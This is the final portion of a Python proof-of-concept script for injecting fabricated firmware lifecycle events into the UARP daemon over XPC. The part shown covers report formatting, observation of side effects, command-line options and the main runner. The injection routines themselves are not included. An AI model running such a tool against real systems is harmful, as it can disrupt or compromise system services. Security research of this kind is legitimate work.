        f"UARP Firmware Injection PoC  v{report.script_version}",
        f"Timestamp:   {report.timestamp}",
        f"Host:        {report.hostname}",
        f"OS:          {report.os_version}  ({report.hw_model})",
        f"uid/euid:    {report.uid}/{report.euid}",
        "",
    ]

    lines += [sep, "INJECTION RESULTS", sep]
    from collections import defaultdict
    by_seq: dict[str, list[InjectionResult]] = defaultdict(list)
    for r in report.injection_results:
        seq_group = r.sequence.split("_")[0] + "_" + r.sequence.split("_")[1] \
            if "_" in r.sequence else r.sequence
        by_seq[seq_group].append(r)

    for seq_group, results in by_seq.items():
        lines.append(f"\n  [{seq_group}]")
        for r in results:
            lines.append(
                f"    {r.service.split('.')[-1]:22s}  "
                f"{r.sequence:38s}  {r.result:16s}  {r.elapsed_ms:5.0f}ms"
            )
            if r.detail and r.result not in ("OPEN",):
                lines.append(f"      {r.detail[:100]}")

    lines += ["", sep, "NOTIFICATIONS FIRED", sep]
    if report.notifications_fired:
        lines += [f"  {n}" for n in report.notifications_fired]
    else:
        lines.append("  None")

    lines += ["", sep, "FILESYSTEM CHANGES", sep]
    changes = snapshot_diff(report.pre_snapshot, report.post_snapshot)
    if changes:
        lines += [f"  {c}" for c in changes]
    else:
        lines.append("  None detected in monitored paths")

    lines += ["", sep, "DAEMON LOG ACTIVITY", sep]
    if report.daemon_logs:
        lines += [f"  {l}" for l in report.daemon_logs]
    else:
        lines.append("  None (may need elevated log level)")

    lines += ["", sep, "SUMMARY", sep]
    s = report.summary
    lines.append(f"  Delivered:           {s.get('delivered', 0)}")
    lines.append(f"  XPC_ERROR:           {s.get('xpc_error', 0)}")
    lines.append(f"  REPLY_RECEIVED:      {s.get('reply_received', 0)}")
    lines.append(f"  TIMEOUT_ALIVE:       {s.get('timeout_alive', 0)}")
    lines.append(f"  Notifications fired: {s.get('notifications_fired', 0)}")
    lines.append(f"  Filesystem changes:  {s.get('filesystem_changes', 0)}")
    lines.append(f"  Daemon log lines:    {s.get('daemon_log_lines', 0)}")
    lines.append("")
    for f_ in s.get("priority_findings", []):
        lines.append(f"  * {f_}")

    txt_path.write_text("\n".join(lines), encoding="utf-8")
    json_path.write_text(
        json.dumps(asdict(report), indent=2, default=str), encoding="utf-8"
    )
    return txt_path, json_path


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------

def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        description="UARP firmware injection PoC with side-effect observation",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    p.add_argument("--verbose", "-v", action="store_true")
    p.add_argument("--settle", type=float, default=SETTLE_SECONDS,
                   metavar="SECONDS")
    p.add_argument("--observe", type=float, default=OBSERVE_SECONDS,
                   metavar="SECONDS",
                   help=f"Observation window after injection (default: {OBSERVE_SECONDS}s)")
    p.add_argument("--output-dir", type=Path, default=OUTPUT_DIR)
    return p.parse_args()


def main() -> int:
    args = parse_args()
    v = args.verbose

    print(f"\n{'=' * 70}")
    print(f"  UARP Firmware Injection PoC  v{SCRIPT_VERSION}")
    print(f"  uid={os.getuid()}  euid={os.geteuid()}")
    print(f"  settle={args.settle}s  observe={args.observe}s")
    print(f"{'=' * 70}\n")
    print("  NOTE: This script sends fabricated firmware lifecycle events")
    print("  to the UARP daemon. Monitor system behavior carefully.")
    print("  All activity is logged to ./logs/\n")

    report = run_poc(
        settle_seconds=args.settle,
        observe_seconds=args.observe,
        verbose=v,
    )

    log(banner("RESULTS SUMMARY"))
    s = report.summary
    log(f"  Delivered:           {s.get('delivered', 0)}")
    log(f"  Notifications fired: {s.get('notifications_fired', 0)}")
    log(f"  Filesystem changes:  {s.get('filesystem_changes', 0)}")
    log(f"  Daemon log lines:    {s.get('daemon_log_lines', 0)}")
    log("")
    for finding in s.get("priority_findings", []):
        log(f"  * {finding}")

    args.output_dir.mkdir(parents=True, exist_ok=True)
    txt, jsn = write_reports(report, args.output_dir)
    log(f"\n  Report:  {txt}")
    log(f"  JSON:    {jsn}\n")
    return 0


if __name__ == "__main__":
    sys.exit(main())
